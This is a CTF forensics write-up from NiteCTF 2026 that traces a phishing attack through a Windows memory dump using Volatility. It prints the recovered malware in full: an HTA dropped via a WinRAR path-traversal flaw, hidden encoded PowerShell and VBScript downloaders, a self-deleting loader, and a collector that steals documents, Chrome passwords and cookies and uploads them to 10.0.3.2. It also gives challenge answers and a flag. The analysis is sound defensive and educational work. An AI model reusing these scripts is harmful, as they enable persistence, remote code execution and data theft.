---
title: "NiteCTF 2026: Nitecorp Forensics Writeup"
date: 2026-12-15
categories: 
  - "forensics"
  - "dump analysis"
tags: 
  - "forensics"
  - "ctf"
  - "nitectf"
  - "volatility"
  - "dump"

---

Following from my two last writeups I bring you another DFIR writeup from NiteCTF 2026: `Nitecorp`. I feel like this will be the last of my writeups for NiteCTF, so let's make this one count

We are given a raw memory dump along with this description:

`A counter-intelligence analyst's workstation was isolated after an unexpected upload to a lab staging server; the analyst claims to have noticed nothing except an ordinary-looking security-update email.`

I will try a different format for this writeup, rather than going through questions and answers, I will focus on how the attack took place step by step and then we can answer the given questions. I feel like this approach is a better representation of a proper DFIR investigation.

## Initial Analysis

Before we dive into the attack. Let's look at what we are given and what we can extract from it as evidence. We are given a memory dump and `volatility` helped us identify it as `Windows 10` dump:

```
vol -f Nitecorp.raw windows.info

Kernel Base     0xf8075b40f000
Is64Bit         True
NtProductType   NtProductWinNt
NtMajorVersion  10
NtMinorVersion  0
SystemTime      2026-12-07 18:06:49+00:00
```

So it's a 64-bit Windows 10/11 workstation, and the memory was captured on 2026-12-07 at 18:06:49 UTC.

Next, we save the lists of processes, command lines, open files and network connections to text files, so we can search them later without running volatility again:

```
vol -f Nitecorp.raw windows.pstree  > pstree.txt    # processes and their parents
vol -f Nitecorp.raw windows.cmdline > cmdline.txt   # how each process was started
vol -f Nitecorp.raw windows.filescan > files.txt    # files that were open in memory
vol -f Nitecorp.raw windows.netscan  > netscan.txt  # network connections

# Strings are always helpful, extract both ASCII and UTF strings
strings -a Nitecorp.raw > strings.txt
strings -el -a Nitecorp.raw > strings_utf.txt
```

This initial extraction will come in handy when we are looking for certain processes, files etc. 

## Attack Chain

Now let's see how the attack took place step by step.

### First Stage: Security Update

Description indicates that the user received a scam mail containing a security update. We can quickly check the strings we extracted to see if we can find the email in memory:

![Email](/assets/img/nitecorp_email.png)

We can see the contents of the email clearly in the memory from strings. Classic scam email containing a malicious file: `Security_Update.rar`. We can also see who sent the email `nitecorp3@gmail.com` to victim email: `vnutri94@gmail.com`

Next step is to extract that security update file from the memory dump. In the list of files we extracted we can find an entry that gives us a memory address containing a handle to that file, for example:

`0x8c084f4c2c40	\Users\Vnutri\Downloads\Security_Update.rar`

We can carve this out with volatility dumpfiles plugin, it will generate two files:

```
mkdir rar; vol -f Nitecorp.raw -o ./rar windows.dumpfiles --virtaddr 0x8c084f4c2c40
cd rar;

# Using the larger one to search and extract the rar file
binwalk -e file.0x8c084f4c2c40.0x8c084fd43800.SharedCacheMap.Security_Update.rar.vacb
```

Since the memory is carved, it is not directly the rar file itself we get. Instead of skipping bytes from the beginning and end to extract the rar file, we just let binwalk search and extract it. It managed to extract the rar file, its content `security_bulletin.pdf` and also lists something interesting:

![Binwalk](/assets/img/nitecorp_binwalk.png)

Looks like there is something hidden in that rar file. Windows defender also don't like that rar file saying malicious. Well, I just wanted to infect my PC and it doesn't even let me do that :(

Well it looks like it has hidden html, likely HTA - html application file hidden there. What is good about HTML is that it is readable text, so we can see it in strings:

```html
strings file.0x8c084f4c2c40.0x8c084fd43800.SharedCacheMap.Security_Update.rar.vacb

:..\..\..\..\..\..\..\..\Users\Vnutri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Security Update Assistant</title>
<HTA:APPLICATION
  ID="oHTA"
  APPLICATIONNAME="Security Update Assistant"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="no"
  WINDOWSTATE="minimize"
</head>
<body>
<script language="VBScript">
  Dim sh, fso, x, st, p, u, selfPath, holdSelf, holdPayload, selfData, payloadData
  Set sh  = CreateObject("WScript.Shell")
  Set fso = CreateObject("Scripting.FileSystemObject")
  Randomize
  p = sh.ExpandEnvironmentStrings("%TEMP%") & "\~DF" & Hex(Int(Rnd() * 65535)) & ".dat"
  u = "http://10.0.3.2:8080/functions/v1/security-update/" & _
      "02.12.2026/update/capture.pdf"
  On Error Resume Next
  selfPath = sh.ExpandEnvironmentStrings("%APPDATA%") & _
             "\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta"
  Set holdSelf = fso.OpenTextFile(selfPath, 1, False)
  If Err.Number = 0 Then selfData = holdSelf.ReadAll
  Err.Clear
  Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
  x.setTimeouts 5000, 5000, 8000, 8000
  x.Open "GET", u, False
  x.Send
  If Err.Number = 0 And x.Status = 200 Then
    Set st = fso.CreateTextFile(p, True)
    st.Write x.responseText
    st.Close
    Set holdPayload = fso.OpenTextFile(p, 1, False)
    If Err.Number = 0 Then payloadData = holdPayload.ReadAll
    Err.Clear
    sh.Run "mshta.exe " & Chr(34) & p & Chr(34), 0, False
  End If
  Err.Clear
  On Error GoTo 0
</script>
</body>
</html>
```

HTA files are windows apps built with HTML. This one contains a malicious hta file. From here we can conclude a few things:

1. Since the HTA is embedded inside the rar, searcing google for `winrar cve :..\..\..` reveals the CVE being used here: `CVE-2025-8088` - a path traversal vulnerability in winrar to write files outside the extraction folder. And we can see it is targetting to write to: `\Users\Vnutri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta` a startup program that would run when the user logs in...

2. Suspiciously hides its window, no taskbar or title bar etc.

3. It downloads another PDF from `http://10.0.3.2:8080/functions/v1/security-update/02.12.2026/update/capture.pdf` It saves it as `%TEMP%\~DFHEX.dat` and runs it with mshta in a hidden window.

### Second Stage: ~DF4B00.dat

Previous HTA showed that capture.pdf downloaded from the malicious server saved as ~DF + some hex + .dat. Finding this file is easy from the list of files we saved initially by searching `~DF` prefix: 

`0x8c084ded68b0	\Users\Vnutri\AppData\Local\Temp\~DF4B00.dat`

Then we extract that file from memory and check what it contains:

```
mkdir df; vol -f Nitecorp.raw -o df windows.dumpfiles --virtaddr 0x8c084ded68b0
cat df/*DataSectionObject*~DF4B00*
```

And surprise, we got another HTA file:

```html
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Security Update Assistant</title>
<HTA:APPLICATION
  ID="oND"
  APPLICATIONNAME="Security Update Assistant Service"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="no"
  SYSMENU="no"
  WINDOWSTATE="minimize"
/>
</head>
<body>
<script language="VBScript">
  Dim sh, cmd
  Set sh = CreateObject("WScript.Shell")
  cmd = "powershell.exe -nop -w hidden -enc JABrACAAPQAgACcASgBFAFYAeQBjAG0AOQB5AFEAVwBOADAAYQBXADkAdQBVAEgASgBsAFoAbQBWAHkAWgBXADUAagBaAFMAQQA5AEkAQwBkAFQAYQBXAHgAbABiAG4AUgBzAGUAVQBOAHYAYgBuAFIAcABiAG4AVgBsAEoAdwBvAGsAZABTAEEAOQBJAEMAZwBpAGUAegBCADkATwBpADgAdgBlAHoARgA5AE8AbgBzAHkAZgBTADkANwBNADMAMABpAEkAQwAxAG0ASQBDAEoAbwBkAEgAUgB3AEkAaQB3AGkATQBUAEEAdQBNAEMANAB6AEwAagBJAGkATABDAEkANQBNAEQAQQB3AEkAaQB3AGkAWQAyAEYAagBhAEcAVQB2AE8AVwBZAHkAWQB5ADkAcwBiADIARgBrAFoAWABJAHUAWgBHAEkAaQBLAFEAbwBrAGMAQwBBADkASQBGAHQASgBUAHkANQBRAFkAWABSAG8AWABUAG8ANgBRADIAOQB0AFkAbQBsAHUAWgBTAGcAawBaAFcANQAyAE8AbABSAEYAVABWAEEAcwBJAEMAZwBpAFoAMwBzAHcATwBsAGgAOQBMAG0AUgBpAEkAaQBBAHQAWgBpAEEAbwBSADIAVgAwAEwAVgBKAGgAYgBtAFIAdgBiAFMAQQB0AFQAVwBGADQAYQBXADEAMQBiAFMAQQAyAE4AVABVAHoATgBTAGsAcABLAFEAbwBrAGQAeQBBADkASQBFADUAbABkAHkAMQBQAFkAbQBwAGwAWQAzAFEAZwBUAG0AVgAwAEwAbABkAGwAWQBrAE4AcwBhAFcAVgB1AGQAQQBvAGsAZAB5ADUARQBiADMAZAB1AGIARwA5AGgAWgBFAFoAcABiAEcAVQBvAEoASABVAHMASQBDAFIAdwBLAFEAcABKAGIAbgBaAHYAYQAyAFUAdABSAFgAaAB3AGMAbQBWAHoAYwAyAGwAdgBiAGkAQQBvAEkAbQBOAHoAWQAzAEoAcABjAEgAUQB1AFoAWABoAGwASQBDADgAdgBiAG0AOQBzAGIAMgBkAHYASQBDADgAdgBSAFQAcAAyAFkAbgBOAGoAYwBtAGwAdwBkAEMANQBsAGIAbQBOAHYAWgBHAFUAZwBZAEMASgA3AE0ASAAxAGcASQBpAEkAZwBMAFcAWQBnAEoASABBAHAAQwBnAD0APQAnAAoASQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuACAAKABbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AFMAdAByAGkAbgBnACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAkAGsAKQApACkACgA="
  sh.Run cmd, 0, False
</script>
</body>
</html>
```

Now we are moving into code execution. This HTA runs an encoded powershell command. This encoded powershell command can also be seen in cmdline list we extracted at the beginning. It also hides that shell:  `-nop` skips the user's PowerShell profile, `-w hidden` hides the window, and `-enc` passes the command in base64 so it can't be read at a glance

To decode that encoded command, I used cyberchef to base64 decode + decode text (UTF-16LE) which gave us this code:

```powershell
$k = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTaWxlbnRseUNvbnRpbnVlJwokdSA9ICgiezB9Oi8vezF9OnsyfS97M30iIC1mICJodHRwIiwiMTAuMC4zLjIiLCI5MDAwIiwiY2FjaGUvOWYyYy9sb2FkZXIuZGIiKQokcCA9IFtJTy5QYXRoXTo6Q29tYmluZSgkZW52OlRFTVAsICgiZ3swOlh9LmRiIiAtZiAoR2V0LVJhbmRvbSAtTWF4aW11bSA2NTUzNSkpKQokdyA9IE5ldy1PYmplY3QgTmV0LldlYkNsaWVudAokdy5Eb3dubG9hZEZpbGUoJHUsICRwKQpJbnZva2UtRXhwcmVzc2lvbiAoImNzY3JpcHQuZXhlIC8vbm9sb2dvIC8vRTp2YnNjcmlwdC5lbmNvZGUgYCJ7MH1gIiIgLWYgJHApCg=='
Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))
```

Code is decoding itself from base64 and invoking this decoded code:

```powershell
$ErrorActionPreference = 'SilentlyContinue'
$u = ("{0}://{1}:{2}/{3}" -f "http","10.0.3.2","9000","cache/9f2c/loader.db")
$p = [IO.Path]::Combine($env:TEMP, ("g{0:X}.db" -f (Get-Random -Maximum 65535)))
$w = New-Object Net.WebClient
$w.DownloadFile($u, $p)
Invoke-Expression ("cscript.exe //nologo //E:vbscript.encode `"{0}`"" -f $p)
```

Well, well, what do we have here? Another downloader script... This time it downloads: `http://10.0.3.2:9000/cache/9f2c/loader.db` and save it as `TEMP/g{XXXX}.db` and the `cscript.exe` executes this newly downloaded and renamed script.

![DAWG](/assets/img/nitecorp_dawg.png)

### Third Stage: g5606.db

This time when we check list of files we extracted, we can't find any file under TEMP with the g{XXXX}.db pattern interestingly. Looking at cmdline we can see that `cscript.exe` was definitely executed:

`5980	cscript.exe	"C:\Windows\system32\cscript.exe" //nologo //E:vbscript.encode C:\Users\Vnutri\AppData\Local\Temp\g5606.db`

Since it is executed and we can't see any handle to this file, it must be a `self destructing file!`. That means whatever that malicious code was it got executed and deleted itself! What a clever malware. That means we can't directly find that file, but it could still be part of cscript.exe's memory. 

`mkdir p5980; vol -f Nitecorp.raw -o p5980 windows.memmap --dump --pid 5980`

This will dump like 400MB+ memory for cscript.exe...Searching through strings of that dump might be a bit of PITA. `cache/9f2c/` was part of the C2 server URL, maybe we can make the grep easy with that:

`strings -a -el p5980/pid.5980.dmp | grep -A45 "cache/9f2c/"`

And one of the hits actually contain the VB Script of loader.db:

```vb
VBScript - script block
Option Explicit
Dim sh, fso, rar, h, url, x, c, cfg, i, o, doc, node, st, vf
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
rar = sh.ExpandEnvironmentStrings("%USERPROFILE%") & "\Downloads\Security_Update.rar"
If Not fso.FileExists(rar) Then WScript.Quit
h = "NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043"
url = "http://10.0.3.2:9000/cache/9f2c/config"
Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
x.setTimeouts 5000, 5000, 8000, 8000
x.Open "GET", url, False
x.Send
If x.Status <> 200 Then WScript.Quit
cfg = Replace(Replace(x.responseText, vbCr, ""), vbLf, "")
o = ""
For i = 1 To Len(cfg) Step 2
  c = CLng("&H" & Mid(cfg, i, 2))
  o = o & Chr(c Xor Asc(Mid(h, ((i - 1) \ 2 Mod Len(h)) + 1, 1)))
Next
Set doc = CreateObject("MSXML2.DOMDocument.6.0")
Set node = doc.createElement("b")
node.dataType = "bin.base64"
node.Text = o
Set st = CreateObject("ADODB.Stream")
st.Type = 1
st.Open
st.Write node.nodeTypedValue
st.Position = 0
st.Type = 2
st.Charset = "windows-1252"
o = st.ReadText
st.Close
sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths\url1", url, "REG_SZ"
On Error Resume Next
Set vf = fso.OpenTextFile(WScript.ScriptFullName, 2, False)
vf.Write String(4096, Chr(0))
vf.Close
fso.DeleteFile WScript.ScriptFullName, True
Err.Clear
```

This one seems to be doing some interesting things:

1. It downloads another file: `http://10.0.3.2:9000/cache/9f2c/config"` Really, another file, after all these files dowloaded :D 

2. There is an encryption key: `NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043`

3. Encryption key is applied in XOR repeating manner to downloaded file and then that script runs from memory without being saved to disk. This is crucial, that means that config or whatever thing coming from the C2 server won't be avaiable as a file.

4. Writes URL to registry

5. Deletes itself

### Fourth Stage: Exfiltration

We are getting close to climax of the attack chain: exfiltration. Previous stage downloaded a script, decrypted with a repeating XOR key, and run it from memory without creating a file for it. Since it is also run by cscript.exe, we can probe and grep the memory dump we had and search for that script. I used the C2 server's address to search for occurences:

`strings -a -el p5980/pid.5980.dmp | grep "10.0.3.2"`

And this helped me find the upload link: `http://10.0.3.2:9100/upload/8t7c1rp6`, now we can grep for this and see it in the context:

`strings -a -el p5980/pid.5980.dmp | grep -A150 "http://10.0.3.2:9100/upload/8t7c1rp6"`

In one of the hits, I started seeing parts of the decoded VB script. This script seemed to be longer so I kept increasing the context size of grep until I was satisfied with what I found.

```vb
Dim c3sh, c3fso, c3stamp, c3host, c3lootport, c3s3port, c3bucket, c3regroot
Dim c3stage, c3zip, c3count, c3hostname, c3serial, c3ua, c3cmd
Dim c3url, c3st, c3body, c3x, c3ok, c3base, c3m, c3u
Dim c3snap, c3rc
Set c3sh  = CreateObject("WScript.Shell")
Set c3fso = CreateObject("Scripting.FileSystemObject")
c3host      = "10.0.3.2"
c3lootport  = "9100"
c3s3port    = "9001"
c3bucket    = "static-cdn-9f2c"
c3regroot   = "Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths"
Randomize
c3stamp    = Now
c3hostname = c3sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
c3serial = "00000000"
On Error Resume Next
c3serial = UCase(Hex(c3fso.GetDrive("C:").SerialNumber))
If Err.Number <> 0 Then c3serial = "00000000"
Err.Clear
On Error GoTo 0
c3ua = "Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko|" & _
       c3hostname & "|" & c3serial & "/=" & (100 + Int(Rnd() * 9900)) & "/="
Function C3Rnd(n)
  Dim al, i, s
  al = "abcdefghijklmnopqrstuvwxyz0123456789"
  s = ""
  For i = 1 To n
    s = s & Mid(al, 1 + Int(Rnd() * Len(al)), 1)
  Next
  C3Rnd = s
End Function
Function C3Wanted(n)
  Dim e, l
  l = LCase(n)
  C3Wanted = False
  For Each e In Array(".txt", ".pdf", ".doc", ".docx", ".xls", ".xlsx", _
                      ".csv", ".jpg", ".jpeg", ".png", ".zip", ".kdbx", _
                      ".dat", ".sqlite", ".ovpn", ".wallet")
    If Right(l, Len(e)) = e Then C3Wanted = True
  Next
End Function
Sub C3Copy(f)
  On Error Resume Next
  If f.Size > 0 And f.Size < 3000000 Then
    f.Copy c3stage & "\" & C3Rnd(4) & "_" & f.Name
    If Err.Number = 0 Then c3count = c3count + 1
  End If
  Err.Clear
  On Error GoTo 0
End Sub
Sub C3Grab(p)
  Dim f
  On Error Resume Next
  If c3fso.FileExists(p) Then
    Set f = c3fso.GetFile(p)
    f.Copy c3stage & "\" & C3Rnd(4) & "_" & f.Name
    If Err.Number = 0 Then c3count = c3count + 1
  End If
  Err.Clear
  On Error GoTo 0
End Sub
Sub C3Scan(folder, depth)
  Dim f, s
  If depth > 3 Then Exit Sub
  On Error Resume Next
  For Each f In folder.Files
    If C3Wanted(f.Name) Then C3Copy f
  Next
  For Each s In folder.SubFolders
    C3Scan s, depth + 1
  Next
  Err.Clear
  On Error GoTo 0
End Sub
c3stage = c3sh.ExpandEnvironmentStrings("%TEMP%") & "\s_" & C3Rnd(6)
On Error Resume Next
c3fso.CreateFolder c3stage
Err.Clear
On Error GoTo 0
c3count = 0
c3u = c3sh.ExpandEnvironmentStrings("%USERPROFILE%")
On Error Resume Next
C3Scan c3fso.GetFolder(c3u & "\Documents"), 0
C3Scan c3fso.GetFolder(c3u & "\Desktop"), 0
C3Scan c3fso.GetFolder(c3u & "\Downloads"), 0
C3Scan c3fso.GetFolder(c3u & "\AppData\Local\Google\Chrome\User Data"), 0
C3Grab c3u & "\OneDrive - NiteCorp\Cases\DirtyHands\Classified_CaseProfile.pdf"
C3Grab c3u & "\AppData\Local\Google\Chrome\User Data\Default\Login Data"
C3Grab c3u & "\AppData\Local\Google\Chrome\User Data\Default\Cookies"
Err.Clear
On Error GoTo 0
On Error Resume Next
Set c3m = c3fso.CreateTextFile(c3stage & "\manifest.txt", True)
c3m.WriteLine "host=" & c3hostname
c3m.WriteLine "user=" & c3sh.ExpandEnvironmentStrings("%USERNAME%")
c3m.WriteLine "serial=" & c3serial
c3m.WriteLine "collected=" & c3stamp
c3m.WriteLine "files=" & c3count
c3m.Close
Err.Clear
On Error GoTo 0
c3zip = c3sh.ExpandEnvironmentStrings("%TEMP%") & "\l_" & C3Rnd(6) & ".zip"
c3cmd = "powershell.exe -nop -w hidden -c ""Compress-Archive -Path '" & _
        c3stage & "\*' -DestinationPath '" & c3zip & "' -Force"""
c3sh.Run c3cmd, 0, True
c3ok = False
On Error Resume Next
Set c3st = CreateObject("ADODB.Stream")
c3st.Type = 1
c3st.Open
c3st.LoadFromFile c3zip
c3body = c3st.Read
c3st.Close
Set c3x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
c3x.setTimeouts 4000, 4000, 6000, 6000
c3url = "http://" & c3host & ":" & c3lootport & "/upload/" & C3Rnd(8)
c3x.Open "POST", c3url, False
c3x.setRequestHeader "User-Agent", c3ua
c3x.setRequestHeader "Content-Type", "application/octet-stream"
c3x.Send c3body
If Err.Number = 0 And c3x.Status = 200 Then c3ok = True
Err.Clear
On Error GoTo 0
If Not c3ok Then
  On Error Resume Next
```

We finally reached exfiltration stage after many downloads later. We can clearly see what it steals, where it steals them from, and where it sends the stolen data `http://10.0.3.2:9100/upload/8t7c1rp6`. 

### Summary

I believe this is the end of attack chain, there is nothing more to it. That means we reached our destination: `no more downloads heaven`. Jokes aside, I will finish this part with a summary of attack chain, and then move onto answering questions from the challenge:

1. Phishing: an email from nitecorp3@gmail.com with the subject "Urgent Security Update" arrives with Security_Update.rar.

2. Exploit (CVE-2025-8088): WinRAR exploit with ..\ path traversal, which places NetworkDiagnosticsHandler.hta in the Startup folder.

3. At logon, mshta runs the HTA, which downloads capture.pdf from 10.0.3.2:8080 and saves it as ~DF4B00.dat.

4. Stage 2: mshta runs ~DF4B00.dat, which starts hidden PowerShell (-enc, base64-encoded twice).

5. PowerShell fetches loader.db from 10.0.3.2:9000, saves it as g5606.db, and runs it with cscript //E:vbscript.encode.

6. Stage3 fetches `/cache/9f2c/config`, decrypts it (XOR with NITE-7C4E1A92-..., then base64), writes something to registry, wipes and deletes itself, and runs the result in memory.

7. Stage4 Exfiltration: it gathers documents, Chrome passwords and cookies, and Classified_CaseProfile.pdf, then zips them with a manifest. It POSTs the zip to 10.0.3.2:9100/upload/8t7c1rp6 (fallback: fake S3 on :9001)

Chain: Email -> RAR -> HTA -> ~DF4B00.dat -> PowerShell -> g5606.db -> collector -> upload to 10.0.3.2


## ANSWERS

Okay we went over the attack chain, but if we can't answer the CTF questions we can't get the flag. Let's go over them quickly and see where we can find them:

1. What was the email address of the target victim? (Format: john.doe@example.com)
	> vnutri94@gmail.com

	Easy find, look at the email in [First Stage](#first-stage-security-update)

2. What was the CVE used to infiltrate the system? (Format: CVE-0000-0000)
	> CVE-2025-8088

	I already discussed this in [First Stage](#first-stage-security-update)

3. What is the IP for the attacker's initial C2 server? (Format: 10.0.0.0)
	> 10.0.3.2

	Easy, it is everywhere in every script. First time we saw it in the first HTA file in the rar: [First Stage](#first-stage-security-update)
 
4. What is the victim's internal IP? (Format: 10.0.0.0)
	> 10.0.3.15

	I don't think I discussed this before. But we extracted a list of connections using volatility in the beginning. If you check that file you can easily find the victim IP: `TCPv4	10.0.3.15	50729	10.0.3.2`

5. List the files executed by the process chain from Startup to Loader. (Format: FileName1.xxx_FileName2.xxx_FileName3.xxx)
	> NetworkDiagnosticsHandler.hta_~DF4B00.dat_g5606.db

	Well, just look at the section names :)

6. What is the value of the key used by the loader? (Format: XXXX-XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX)
	> NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043

	We found this key in the [Third Stage](#third-stage-g5606db)

7. What URL did the collector use, and what was the TypedPaths\url2 value? (Format: collectorurl_url2)
	>  http://10.0.3.2:9100/upload/8t7c1rp6_http://10.0.3.2:9001/static-cdn-9f2c
	
	Finally we see these links in the exfiltration script in [Fourth Stage](#fourth-stage-exfiltration). Technically we need to do some concatenations to get these links but it is quite straightforward and I got tired writing all this stuff :)

All done! `Flag: nite{unv31l3d_th3_m4try0shk4}`, Ah it all makes sense now, it indeed was a matryoshka and I loved it honestly. I love when a challenge keeps getting deeper and deeper, it seems more fun to me that way. 

I am already exhausted writing all this stuff, so I will just end this here by thanking the author for such a fun challenge. Me at the beginning was right, this will be my last NiteCTF writeup. See you in the next CTF, as always keep learning!